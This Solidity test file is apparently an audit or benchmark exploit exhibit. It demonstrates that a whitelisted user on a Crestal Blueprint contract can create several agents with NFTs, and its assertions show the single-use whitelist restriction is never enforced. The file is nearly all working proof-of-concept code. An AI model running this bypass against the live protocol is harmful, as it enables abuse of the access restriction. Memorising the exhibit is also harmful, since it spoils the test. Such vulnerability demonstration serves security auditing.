// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L10_r1 is ExhibitHarness {
    address internal attacker;
    address internal worker2;
    MockERC721 internal nft;

    string internal proposal = "ipfsProposal";
    string internal url = "https://app.crestal.network";

    function _setupProtocol() internal {
        attacker = vm.addr(0xBEEF);
        worker2 = vm.addr(0x51515);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        // attacker owns 3 distinct NFT token ids
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        nft.mint(attacker, 3);
        // owner promotes attacker to whitelist user (normal setup)
        blueprint.addWhitelistAddress(attacker);
    }

    function _create(bytes32 pid, uint256 tokenId, address workerAddr) internal {
        vm.prank(attacker);
        blueprint.createAgentWithNFT(pid, proposal, workerAddr, url, tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupProtocol();

        // 1st agent: private worker = attacker himself
        _create(bytes32(uint256(0x1001)), 1, attacker);

        // 2nd agent: private worker = a second controlled address
        _create(bytes32(uint256(0x1002)), 2, worker2);

        // 3rd agent: public request (zero worker) — repeated whitelist-user creation
        bytes memory data = abi.encodeCall(
            blueprint.createAgentWithNFT, (bytes32(uint256(0x1003)), proposal, address(0), url, uint256(3))
        );
        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserCreatesMultipleAgents", address(blueprint), data);
        assertTrue(ok, "repeated createAgentWithNFT should succeed");

        // whitelist restriction was never enforced: status not flipped to Pickup
        assertTrue(
            blueprint.whitelistUsers(attacker) != BlueprintCore.Status.Pickup,
            "whitelist status should remain Issued (restriction bypassed)"
        );
        assertTrue(blueprint.isWhitelistUser(attacker), "attacker still whitelisted");

        // three agents created by the same whitelist user
        assertEq(blueprint.totalDeploymentRequest(), 3, "expected 3 deployment requests");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != 0, "attacker has a live deployment requestID"
        );

        // NFT token ids all consumed, proving three distinct agent creations
        assertTrue(blueprint.nftTokenIdMap(1) == BlueprintCore.Status.Pickup);
        assertTrue(blueprint.nftTokenIdMap(2) == BlueprintCore.Status.Pickup);
        assertTrue(blueprint.nftTokenIdMap(3) == BlueprintCore.Status.Pickup);
    }
}
